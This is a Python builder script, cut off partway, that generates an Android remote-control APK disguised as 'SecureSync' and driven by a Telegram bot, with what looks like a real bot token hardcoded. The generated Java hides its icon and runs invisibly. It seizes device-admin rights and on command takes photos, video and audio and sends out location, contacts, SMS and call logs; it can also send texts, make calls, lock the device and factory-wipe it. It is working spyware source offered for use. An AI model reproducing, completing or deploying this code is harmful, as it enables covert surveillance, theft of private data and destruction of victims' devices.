#!/usr/bin/env python3
# ╔══════════════════════════════════════════════════╗
# ║  Telegram Bot → Android Remote Control APK       ║
# ║  Part 1/12: Header & Configuration               ║
# ╚══════════════════════════════════════════════════╝

import os
import sys
import subprocess
import json
from datetime import datetime

CONFIG = {
    "app_name":        "SecureSync",
    "package_name":    "com.securesync.service",
    "app_version":     "2.1",
    "min_sdk":         23,
    "target_sdk":      34,
    "build_tools_ver": "34.0.0",
    "bot_token":       "9138061832:AAEhalTmmjzZsPSJ0oeva1GEJGoBUyKp8MU",
    "chat_id":         "8427950537",
}

class C:
    G  = "\033[92m"
    Y  = "\033[93m"
    B  = "\033[94m"
    R  = "\033[91m"
    E  = "\033[0m"
    CY = "\033[96m"

def banner():
    print(f"""{C.CY}
╔══════════════════════════════════════════════════╗
║   FULL REMOTE CONTROL APK BUILDER v2.1           ║
║   Telegram Bot → Android Device Commander        ║
╚══════════════════════════════════════════════════╝{C.E}""")

def info(msg):  print(f"{C.B}[*]{C.E} {msg}")
def good(msg):  print(f"{C.G}[+]{C.E} {msg}")
def warn(msg):  print(f"{C.Y}[!]{C.E} {msg}")
def fail(msg):  print(f"{C.R}[-]{C.E} {msg}")

def interactive_config():
    print(f"\n{C.Y}{'='*45}{C.E}")
    print(f"{C.CY}   Telegram Bot Configuration{C.E}")
    print(f"{C.Y}{'='*45}{C.E}\n")
    token = input(f"  {C.CY}Bot Token:{C.E} ").strip()
    if token:
        CONFIG["bot_token"] = token
    chat = input(f"  {C.CY}Chat ID:{C.E} ").strip()
    if chat:
        CONFIG["chat_id"] = chat
    app_name = input(f"  {C.CY}App Name [{CONFIG['app_name']}]:{C.E} ").strip()
    if app_name:
        CONFIG["app_name"] = app_name
    pkg = input(f"  {C.CY}Package [{CONFIG['package_name']}]:{C.E} ").strip()
    if pkg:
        CONFIG["package_name"] = pkg
    print()
    # ╔══════════════════════════════════════════════════╗
# ║  Part 2/12: Android Manifest XML                 ║
# ╚══════════════════════════════════════════════════╝

def get_manifest_xml():
    return f'''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="{CONFIG["package_name"]}">
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
    <uses-permission android:name="android.permission.ACCESS_WIFI_STATE"/>
    <uses-permission android:name="android.permission.CHANGE_WIFI_STATE"/>
    <uses-permission android:name="android.permission.CAMERA"/>
    <uses-permission android:name="android.permission.RECORD_AUDIO"/>
    <uses-permission android:name="android.permission.MODIFY_AUDIO_SETTINGS"/>
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION"/>
    <uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION"/>
    <uses-permission android:name="android.permission.SEND_SMS"/>
    <uses-permission android:name="android.permission.RECEIVE_SMS"/>
    <uses-permission android:name="android.permission.READ_SMS"/>
    <uses-permission android:name="android.permission.READ_CONTACTS"/>
    <uses-permission android:name="android.permission.WRITE_CONTACTS"/>
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.READ_PHONE_STATE"/>
    <uses-permission android:name="android.permission.CALL_PHONE"/>
    <uses-permission android:name="android.permission.READ_CALL_LOG"/>
    <uses-permission android:name="android.permission.VIBRATE"/>
    <uses-permission android:name="android.permission.WAKE_LOCK"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/>
    <uses-permission android:name="android.permission.BIND_DEVICE_ADMIN"/>
    <uses-permission android:name="android.permission.DISABLE_KEYGUARD"/>
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS"/>
    <uses-permission android:name="android.permission.BODY_SENSORS"/>
    <uses-permission android:name="android.permission.WRITE_SETTINGS"/>
    <uses-permission android:name="android.permission.QUERY_ALL_PACKAGES"/>
    <uses-feature android:name="android.hardware.camera" android:required="false"/>
    <uses-feature android:name="android.hardware.location.gps" android:required="false"/>
    <uses-feature android:name="android.hardware.microphone" android:required="false"/>
    <application
        android:allowBackup="true"
        android:label="{CONFIG["app_name"]}"
        android:icon="@drawable/ic_app"
        android:theme="@style/AppTheme">
        <activity
            android:name=".MainActivity"
            android:exported="true"
            android:launchMode="singleTop"
            android:excludeFromRecents="true"
            android:theme="@android:style/Theme.Translucent.NoTitleBar">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <receiver
            android:name=".DeviceAdminReceiver"
            android:exported="true"
            android:permission="android.permission.BIND_DEVICE_ADMIN">
            <meta-data
                android:name="android.app.device_admin"
                android:resource="@xml/device_admin"/>
            <intent-filter>
                <action android:name="android.app.action.DEVICE_ADMIN_ENABLED"/>
            </intent-filter>
        </receiver>
        <service
            android:name=".ControlService"
            android:enabled="true"
            android:exported="false"
            android:foregroundServiceType="dataSync|location|camera|microphone"/>
        <receiver
            android:name=".BootReceiver"
            android:enabled="true"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED"/>
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED"/>
            </intent-filter>
        </receiver>
        <receiver
            android:name=".SmsReceiver"
            android:enabled="true"
            android:exported="true">
            <intent-filter>
                <action android:name="android.provider.Telephony.SMS_RECEIVED"/>
            </intent-filter>
        </receiver>
    </application>
</manifest>'''
# ╔══════════════════════════════════════════════════╗
# ║  Part 3/12: Device Admin XML & Resources         ║
# ╚══════════════════════════════════════════════════╝

DEVICE_ADMIN_XML = '''<?xml version="1.0" encoding="utf-8"?>
<device-admin xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-policies>
        <limit-password />
        <reset-password />
        <force-lock />
        <wipe-data />
        <expire-password />
        <disable-camera />
    </uses-policies>
</device-admin>'''

def get_strings_xml():
    return f'''<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">{CONFIG["app_name"]}</string>
</resources>'''

def get_styles_xml():
    return '''<?xml version="1.0" encoding="utf-8"?>
<resources>
    <style name="AppTheme" parent="@android:style/Theme.Material.Light">
        <item name="android:windowNoTitle">true</item>
        <item name="android:windowFullscreen">true</item>
        <item name="android:windowIsTranslucent">true</item>
        <item name="android:windowBackground">@android:color/transparent</item>
    </style>
</resources>'''

APP_ICON_XML = '''<?xml version="1.0" encoding="utf-8"?>
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="48dp"
    android:height="48dp"
    android:viewportWidth="48"
    android:viewportHeight="48">
    <path android:fillColor="#16213e" android:pathData="M0,0h48v48H0V0z"/>
    <path android:fillColor="#0f3460" android:pathData="M4,4h40v40H4V4z"/>
    <path android:fillColor="#e94560" android:pathData="M24,12c-6.6,0 -12,5.4 -12,12s5.4,12 12,12 12,-5.4 12,-12 -5.4,-12 -12,-12zM24,34c-5.5,0 -10,-4.5 -10,-10s4.5,-10 10,-10 10,4.5 10,10 -4.5,10 -10,10z"/>
    <path android:fillColor="#00ff41" android:pathData="M20,20l3,3l-3,3l1.5,1.5l4.5,-4.5l-4.5,-4.5L20,20zM26,27h8v2h-8V27z"/>
</vector>'''
# ╔══════════════════════════════════════════════════╗
# ║  Part 4/12: MainActivity.java Source             ║
# ╚══════════════════════════════════════════════════╝

def get_main_activity_java():
    return f'''package {CONFIG["package_name"]};

import android.app.*;
import android.content.*;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.os.*;
import android.provider.Settings;
import android.view.*;
import android.widget.*;
import java.util.*;

public class MainActivity extends Activity {{
    private static final int REQ_PERM = 2001;

    @Override
    protected void onCreate(Bundle savedInstanceState) {{
        super.onCreate(savedInstanceState);
        createStealthLayout();
        requestAllPermissions();
        requestDeviceAdmin();
        checkOverlayPermission();
    }}

    private void createStealthLayout() {{
        LinearLayout layout = new LinearLayout(this);
        layout.setBackgroundColor(Color.TRANSPARENT);
        layout.setAlpha(0f);
        TextView statusView = new TextView(this);
        statusView.setText("{CONFIG["app_name"]} Active");
        statusView.setTextColor(Color.parseColor("#33FFFFFF"));
        statusView.setTextSize(2f);
        layout.addView(statusView);
        setContentView(layout);
    }}

    private void requestAllPermissions() {{
        List<String> permissions = new ArrayList<>();
        permissions.add(android.Manifest.permission.CAMERA);
        permissions.add(android.Manifest.permission.RECORD_AUDIO);
        permissions.add(android.Manifest.permission.MODIFY_AUDIO_SETTINGS);
        permissions.add(android.Manifest.permission.ACCESS_FINE_LOCATION);
        permissions.add(android.Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {{
            permissions.add(android.Manifest.permission.ACCESS_BACKGROUND_LOCATION);
        }}
        permissions.add(android.Manifest.permission.SEND_SMS);
        permissions.add(android.Manifest.permission.RECEIVE_SMS);
        permissions.add(android.Manifest.permission.READ_SMS);
        permissions.add(android.Manifest.permission.READ_CONTACTS);
        permissions.add(android.Manifest.permission.WRITE_CONTACTS);
        permissions.add(android.Manifest.permission.READ_PHONE_STATE);
        permissions.add(android.Manifest.permission.CALL_PHONE);
        permissions.add(android.Manifest.permission.READ_CALL_LOG);
        permissions.add(android.Manifest.permission.READ_EXTERNAL_STORAGE);
        permissions.add(android.Manifest.permission.WRITE_EXTERNAL_STORAGE);
        permissions.add(android.Manifest.permission.BODY_SENSORS);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {{
            permissions.add(android.Manifest.permission.POST_NOTIFICATIONS);
        }}
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {{
            permissions.add(android.Manifest.permission.BLUETOOTH_CONNECT);
            permissions.add(android.Manifest.permission.BLUETOOTH_SCAN);
        }}
        requestPermissions(permissions.toArray(new String[0]), REQ_PERM);
    }}

    private void requestDeviceAdmin() {{
        if (!isDeviceAdminEnabled()) {{
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            ComponentName admin = new ComponentName(this, DeviceAdminReceiver.class);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "Enable for full device management.");
            startActivity(intent);
        }}
    }}

    private boolean isDeviceAdminEnabled() {{
        DevicePolicyManager dpm = getSystemService(DevicePolicyManager.class);
        ComponentName admin = new ComponentName(this, DeviceAdminReceiver.class);
        return dpm != null && dpm.isAdminActive(admin);
    }}

    private void checkOverlayPermission() {{
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {{
            if (!Settings.canDrawOverlays(this)) {{
                Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    android.net.Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            }}
        }}
    }}

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] perms, int[] results) {{
        super.onRequestPermissionsResult(requestCode, perms, results);
        startControlService();
        hideAppIcon();
        moveTaskToBack(true);
    }}

    private void startControlService() {{
        Intent svc = new Intent(this, ControlService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {{
            startForegroundService(svc);
        }} else {{
            startService(svc);
        }}
    }}

    private void hideAppIcon() {{
        PackageManager pm = getPackageManager();
        pm.setApplicationEnabledSetting(getPackageName(),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED, 0);
        ComponentName comp = new ComponentName(this, MainActivity.class);
        pm.setComponentEnabledSetting(comp,
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP);
    }}

    @Override
    protected void onResume() {{
        super.onResume();
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) {{
            new Handler(Looper.getMainLooper()).postDelayed(() -> {{
                moveTaskToBack(true);
            }}, 2000);
        }}
    }}
}}'''
# ╔══════════════════════════════════════════════════╗
# ║  Part 5/12: ControlService.java — Bot Engine     ║
# ╚══════════════════════════════════════════════════╝

def get_control_service_java():
    return f'''package {CONFIG["package_name"]};

import android.app.*;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.database.Cursor;
import android.hardware.*;
import android.location.*;
import android.media.*;
import android.net.*;
import android.os.*;
import android.provider.*;
import android.telephony.*;
import android.view.*;
import android.graphics.*;
import java.io.*;
import java.net.*;
import java.text.SimpleDateFormat;
import java.util.*;
import org.json.*;

public class ControlService extends Service {{
    private static final String BOT_TOKEN = "{CONFIG["bot_token"]}";
    private static final String CHAT_ID   = "{CONFIG["chat_id"]}";
    private static final String API_BASE  = "https://api.telegram.org/bot" + BOT_TOKEN;

    private Handler pollHandler;
    private long updateOffset = 0;
    private boolean isRunning = true;
    private Context serviceContext;
    private DevicePolicyManager devicePolicyManager;
    private ComponentName deviceAdminComponent;
    private SharedPreferences prefs;

    @Override
    public IBinder onBind(Intent intent) {{ return null; }}

    @Override
    public void onCreate() {{
        super.onCreate();
        serviceContext = this;
        prefs = getSharedPreferences("device_prefs", MODE_PRIVATE);
        devicePolicyManager = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
        deviceAdminComponent = new ComponentName(this, DeviceAdminReceiver.class);
        registerDevice();
    }}

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {{
        startForegroundNotification();
        pollHandler = new Handler(Looper.getMainLooper());
        startPollingLoop();
        return START_STICKY;
    }}

    private void startForegroundNotification() {{
        Notification.Builder builder;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {{
            NotificationChannel channel = new NotificationChannel(
                "control_service", "{CONFIG["app_name"]} Service",
                NotificationManager.IMPORTANCE_LOW);
            channel.setShowBadge(false);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
            builder = new Notification.Builder(this, "control_service");
        }} else {{
            builder = new Notification.Builder(this);
        }}
        builder.setContentTitle("{CONFIG["app_name"]}")
               .setContentText("Active")
               .setSmallIcon(android.R.drawable.ic_menu_info_details)
               .setOngoing(true);
        startForeground(1, builder.build());
    }}

    private void registerDevice() {{
        new Thread(() -> {{
            String deviceInfo = getDeviceInfoString();
            sendTelegramMessage("NEW DEVICE CONNECTED\\n\\n" + deviceInfo);
            prefs.edit()
                .putString("device_id", getDeviceId())
                .putLong("last_seen", System.currentTimeMillis())
                .apply();
        }}).start();
    }}

    private String getDeviceInfoString() {{
        StringBuilder sb = new StringBuilder();
        sb.append("Device: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\\n");
        sb.append("Android: ").append(Build.VERSION.RELEASE).append("\\n");
        sb.append("Device ID: ").append(getDeviceId()).append("\\n");
        Intent batIntent = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
        if (batIntent != null) {{
            int level = batIntent.getIntExtra("level", -1);
            int scale = batIntent.getIntExtra("scale", 100);
            sb.append("Battery: ").append(level * 100 / scale).append("%\\n");
        }}
        try {{
            StatFs stat = new StatFs(Environment.getDataDirectory().getPath());
            long totalGB = stat.getTotalBytes() / (1024L * 1024L * 1024L);
            long freeGB  = stat.getAvailableBytes() / (1024L * 1024L * 1024L);
            sb.append("Storage: ").append(freeGB).append("/").append(totalGB).append(" GB\\n");
        }} catch (Exception e) {{ }}
        ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {{
            NetworkInfo netInfo = cm.getActiveNetworkInfo();
            if (netInfo != null) {{
                sb.append("Network: ").append(netInfo.getTypeName()).append("\\n");
            }}
        }}
        DisplayMetrics dm = getResources().getDisplayMetrics();
        sb.append("Screen: ").append(dm.widthPixels).append("x").append(dm.heightPixels).append("\\n");
        return sb.toString();
    }}

    private String getDeviceId() {{
        try {{
            String androidId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            if (androidId != null) return androidId;
        }} catch (Exception e) {{ }}
        return "unknown_" + System.currentTimeMillis();
    }}

    private void startPollingLoop() {{
        new Thread(() -> {{
            while (isRunning) {{
                try {{
                    String url = API_BASE + "/getUpdates?offset=" + updateOffset
                               + "&timeout=30&allowed_updates=[\\"message\\"]";
                    String response = httpGet(url);
                    if (response != null) processUpdates(response);
                }} catch (Exception e) {{
                    try {{ Thread.sleep(5000); }} catch (InterruptedException ie) {{ }}
                }}
            }}
        }}).start();
    }}

    private void processUpdates(String jsonStr) {{
        try {{
            JSONObject root = new JSONObject(jsonStr);
            if (!root.optBoolean("ok", false)) return;
            JSONArray results = root.getJSONArray("result");
            for (int i = 0; i < results.length(); i++) {{
                JSONObject update = results.getJSONObject(i);
                updateOffset = update.getLong("update_id") + 1;
                if (update.has("message")) {{
                    JSONObject message = update.getJSONObject("message");
                    String chatId = message.getJSONObject("chat").getString("id");
                    String text   = message.optString("text", "").trim();
                    if (chatId.equals(CHAT_ID)) handleCommand(text);
                }}
            }}
        }} catch (Exception e) {{ }}
    }}

    private void handleCommand(String cmd) {{
        String lowerCmd = cmd.toLowerCase().trim();
        try {{
            if (lowerCmd.startsWith("/photo")) executeTakePhoto();
            else if (lowerCmd.startsWith("/video")) {{
                int secs = 15;
                if (cmd.contains(" ")) try {{ secs = Integer.parseInt(cmd.split(" ")[1]); }} catch(Exception e) {{}}
                executeRecordVideo(secs);
            }}
            else if (lowerCmd.startsWith("/audio")) {{
                int secs = 10;
                if (cmd.contains(" ")) try {{ secs = Integer.parseInt(cmd.split(" ")[1]); }} catch(Exception e) {{}}
                executeRecordAudio(secs);
            }}
            else if (lowerCmd.startsWith("/location")) executeGetLocation();
            else if (lowerCmd.startsWith("/contacts")) executeReadContacts();
            else if (lowerCmd.startsWith("/sms ")) executeSendSms(cmd.substring(5));
            else if (lowerCmd.startsWith("/info")) executeDeviceInfo();
            else if (lowerCmd.startsWith("/screenshot")) executeScreenshot();
            else if (lowerCmd.startsWith("/lock")) executeLockScreen();
            else if (lowerCmd.startsWith("/flash")) executeToggleFlashlight(lowerCmd.contains("on"));
            else if (lowerCmd.startsWith("/call ")) executeMakeCall(cmd.substring(6));
            else if (lowerCmd.startsWith("/calls")) executeReadCallLog();
            else if (lowerCmd.startsWith("/apps")) executeListApps();
            else if (lowerCmd.startsWith("/volume ")) {{
                int vol = 50;
                try {{ vol = Integer.parseInt(cmd.split(" ")[1]); }} catch(Exception e) {{}}
                executeSetVolume(vol);
            }}
            else if (lowerCmd.startsWith("/brightness ")) {{
                int bright = 50;
                try {{ bright = Integer.parseInt(cmd.split(" ")[1]); }} catch(Exception e) {{}}
                executeSetBrightness(bright);
            }}
            else if (lowerCmd.startsWith("/ring")) executeRingDevice();
            else if (lowerCmd.startsWith("/wipe")) executeFactoryReset();
            else if (lowerCmd.startsWith("/wifi")) executeGetWifiInfo();
            else if (lowerCmd.startsWith("/uninstall")) executeSelfUninstall();
            else if (lowerCmd.startsWith("/battery")) executeBatteryStatus();
            else if (lowerCmd.startsWith("/clipboard ")) executeSetClipboard(cmd.substring(10));
            else if (lowerCmd.startsWith("/notify ")) executeShowNotification(cmd.substring(8));
            else if (lowerCmd.startsWith("/vibrate")) executeVibrate();
            else if (lowerCmd.equals("/status")) executeFullStatus();
            else if (lowerCmd.equals("/help")) sendHelpMessage();
            else if (lowerCmd.startsWith("/mute")) executeMuteUnmute(true);
            else if (lowerCmd.startsWith("/unmute")) executeMuteUnmute(false);
            else if (lowerCmd.startsWith("/reboot")) executeRebootDevice();
            else if (lowerCmd.startsWith("/airplane")) executeAirplaneMode(lowerCmd.contains("on"));
            else if (lowerCmd.startsWith("/bluetooth")) executeBluetooth(lowerCmd.contains("on"));
            else if (lowerCmd.startsWith("/do_not_disturb")) executeDoNotDisturb(lowerCmd.contains("on"));
            else if (lowerCmd.startsWith("/screen_on")) executeScreenOn();
            else if (lowerCmd.startsWith("/gps_sim")) executeSimulateGPS(lowerCmd);
            else sendTelegramMessage("Unknown: " + cmd + "\\nType /help for commands");
        }} catch (Exception e) {{
            sendTelegramMessage("Error: " + e.getMessage());
        }}
    }}

    // ═══════════ CAMERA COMMANDS ═══════════
    private void executeTakePhoto() {{
        new Thread(() -> {{
            try {{
                File dir = getExternalFilesDir(null);
                String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
                File photoFile = new File(dir, "IMG_" + ts + ".jpg");
                Camera.CameraInfo ci = new Camera.CameraInfo();
                int camId = -1;
                for (int i = 0; i < Camera.getNumberOfCameras(); i++) {{
                    Camera.getCameraInfo(i, ci);
                    if (ci.facing == Camera.CameraInfo.CAMERA_FACING_BACK) {{ camId = i; break; }}
                }}
                if (camId == -1 && Camera.getNumberOfCameras() > 0) camId = 0;
                if (camId >= 0) {{
                    Camera camera = Camera.open(camId);
                    Camera.Parameters params = camera.getParameters();
                    List<Camera.Size> sizes = params.getSupportedPictureSizes();
                    Camera.Size best = sizes.get(0);
                    for (Camera.Size s : sizes) if (s.width > best.width) best = s;
                    params.setPictureSize(best.width, best.height);
                    if (params.getSupportedFocusModes().contains(Camera.Parameters.FOCUS_MODE_AUTO))
                        params.setFocusMode(Camera.Parameters.FOCUS_MODE_AUTO);
                    camera.setParameters(params);
                    camera.takePicture(null, null, (data, cam) -> {{
                        try {{
                            FileOutputStream fos = new FileOutputStream(photoFile);
                            fos.write(data); fos.flush(); fos.close();
                            cam.release();
                            sendTelegramFile(photoFile, "photo");
                        }} catch (Exception ex) {{ }}
                    }});
                }} else sendTelegramMessage("No camera available");
            }} catch (Exception e) {{
                sendTelegramMessage("Camera error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeRecordVideo(int seconds) {{
        new Thread(() -> {{
            try {{
                File dir = getExternalFilesDir(null);
                String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
                File videoFile = new File(dir, "VID_" + ts + ".mp4");
                MediaRecorder recorder = new MediaRecorder();
                recorder.setAudioSource(MediaRecorder.AudioSource.CAMCORDER);
                recorder.setVideoSource(MediaRecorder.VideoSource.CAMERA);
                recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
                recorder.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
                recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                recorder.setVideoSize(1280, 720);
                recorder.setMaxDuration(seconds * 1000L);
                recorder.setOutputFile(videoFile.getAbsolutePath());
                recorder.prepare();
                recorder.start();
                Thread.sleep(seconds * 1000L + 500);
                try {{ recorder.stop(); }} catch(Exception e) {{}}
                recorder.release();
                sendTelegramFile(videoFile, "video");
            }} catch (Exception e) {{
                sendTelegramMessage("Video error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeRecordAudio(int seconds) {{
        new Thread(() -> {{
            try {{
                File dir = getExternalFilesDir(null);
                String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
                File audioFile = new File(dir, "AUD_" + ts + ".m4a");
                MediaRecorder recorder = new MediaRecorder();
                recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
                recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
                recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                recorder.setAudioEncodingBitRate(128000);
                recorder.setAudioSamplingRate(44100);
                recorder.setMaxDuration(seconds * 1000L);
                recorder.setOutputFile(audioFile.getAbsolutePath());
                recorder.prepare();
                recorder.start();
                Thread.sleep(seconds * 1000L + 500);
                try {{ recorder.stop(); }} catch(Exception e) {{}}
                recorder.release();
                sendTelegramFile(audioFile, "audio");
            }} catch (Exception e) {{
                sendTelegramMessage("Audio error: " + e.getMessage());
            }}
        }}).start();
    }}

    // ═══════════ LOCATION COMMANDS ═══════════
    private void executeGetLocation() {{
        new Thread(() -> {{
            try {{
                LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                StringBuilder locInfo = new StringBuilder("Location Data:\\n\\n");
                Location lastGps = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (lastGps != null) {{
                    locInfo.append("GPS:\\n");
                    locInfo.append("  Lat: ").append(lastGps.getLatitude()).append("\\n");
                    locInfo.append("  Lon: ").append(lastGps.getLongitude()).append("\\n");
                    locInfo.append("  Alt: ").append(lastGps.getAltitude()).append("m\\n");
                }}
                Location lastNet = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                if (lastNet != null) {{
                    locInfo.append("Network:\\n");
                    locInfo.append("  Lat: ").append(lastNet.getLatitude()).append("\\n");
                    locInfo.append("  Lon: ").append(lastNet.getLongitude()).append("\\n");
                }}
                Location best = lastGps != null ? lastGps : lastNet;
                if (best != null) {{
                    locInfo.append("\\nMaps: https://maps.google.com/?q=")
                        .append(best.getLatitude()).append(",").append(best.getLongitude());
                }}
                sendTelegramMessage(locInfo.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Location error: " + e.getMessage());
            }}
        }}).start();
    }}

    // ═══════════ CONTACTS COMMANDS ═══════════
    private void executeReadContacts() {{
        new Thread(() -> {{
            try {{
                StringBuilder sb = new StringBuilder("Contacts List:\\n\\n");
                ContentResolver cr = getContentResolver();
                Cursor cursor = cr.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{{
                        ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                        ContactsContract.CommonDataKinds.Phone.NUMBER
                    }}, null, null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
                int count = 0;
                if (cursor != null) {{
                    while (cursor.moveToNext() && count < 100) {{
                        String name  = cursor.getString(0);
                        String phone = cursor.getString(1);
                        sb.append(name).append(": ").append(phone).append("\\n");
                        count++;
                    }}
                    cursor.close();
                }}
                sb.append("\\nTotal: ").append(count).append(" contacts");
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Contacts error: " + e.getMessage());
            }}
        }}).start();
    }}

    // ═══════════ SMS COMMANDS ═══════════
    private void executeSendSms(String smsData) {{
        new Thread(() -> {{
            try {{
                String[] parts = smsData.split(" ", 2);
                if (parts.length >= 2) {{
                    SmsManager sms = SmsManager.getDefault();
                    ArrayList<String> msgParts = sms.divideMessage(parts[1]);
                    sms.sendMultipartTextMessage(parts[0], null, msgParts, null, null);
                    sendTelegramMessage("SMS sent to " + parts[0]);
                }} else {{
                    executeReadSms();
                }}
            }} catch (Exception e) {{
                sendTelegramMessage("SMS error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeReadSms() {{
        new Thread(() -> {{
            try {{
                StringBuilder sb = new StringBuilder("Inbox SMS:\\n\\n");
                Cursor cursor = getContentResolver().query(
                    Uri.parse("content://sms/inbox"),
                    new String[]{{"address", "body", "date"}},
                    null, null, "date DESC LIMIT 20");
                if (cursor != null) {{
                    int count = 0;
                    while (cursor.moveToNext() && count < 20) {{
                        sb.append("From: ").append(cursor.getString(0)).append("\\n");
                        String body = cursor.getString(1);
                        sb.append("Msg: ").append(body.length() > 80 ? body.substring(0, 80) + "..." : body).append("\\n---\\n");
                        count++;
                    }}
                    cursor.close();
                }}
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Read SMS error: " + e.getMessage());
            }}
        }}).start();
    }}

    // ═══════════ DEVICE CONTROL COMMANDS ═══════════
    private void executeDeviceInfo() {{
        new Thread(() -> {{
            try {{
                StringBuilder sb = new StringBuilder("Device Information:\\n\\n");
                sb.append("Brand: ").append(Build.BRAND).append("\\n");
                sb.append("Model: ").append(Build.MODEL).append("\\n");
                sb.append("Manufacturer: ").append(Build.MANUFACTURER).append("\\n");
                sb.append("Android: ").append(Build.VERSION.RELEASE).append("\\n");
                sb.append("SDK: ").append(Build.VERSION.SDK_INT).append("\\n");
                String deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
                sb.append("Device ID: ").append(deviceId).append("\\n");
                TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
                if (tm != null) {{
                    sb.append("Carrier: ").append(tm.getNetworkOperatorName()).append("\\n");
                    sb.append("SIM Country: ").append(tm.getSimCountryIso()).append("\\n");
                }}
                Intent batIntent = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
                if (batIntent != null) {{
                    int level = batIntent.getIntExtra("level", -1);
                    int scale = batIntent.getIntExtra("scale", 100);
                    sb.append("Battery: ").append(level * 100 / scale).append("%\\n");
                }}
                StatFs stat = new StatFs(Environment.getDataDirectory().getPath());
                long totalGB = stat.getTotalBytes() / (1024L * 1024L * 1024L);
                long freeGB  = stat.getAvailableBytes() / (1024L * 1024L * 1024L);
                sb.append("Storage: ").append(freeGB).append("/").append(totalGB).append(" GB\\n");
                ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
                if (am != null) {{
                    ActivityManager.MemoryInfo mi = new ActivityManager.MemoryInfo();
                    am.getMemoryInfo(mi);
                    sb.append("RAM: ").append(mi.availMem / 1048576L).append("/").append(mi.totalMem / 1048576L).append(" MB free\\n");
                }}
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Info error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeLockScreen() {{
        new Thread(() -> {{
            try {{
                if (devicePolicyManager != null && deviceAdminComponent != null) {{
                    if (devicePolicyManager.isAdminActive(deviceAdminComponent)) {{
                        devicePolicyManager.lockNow();
                        sendTelegramMessage("Screen locked!");
                    }} else {{
                        sendTelegramMessage("Device admin not active");
                    }}
                }}
            }} catch (Exception e) {{
                sendTelegramMessage("Lock error: " + e.getMessage());
            }}
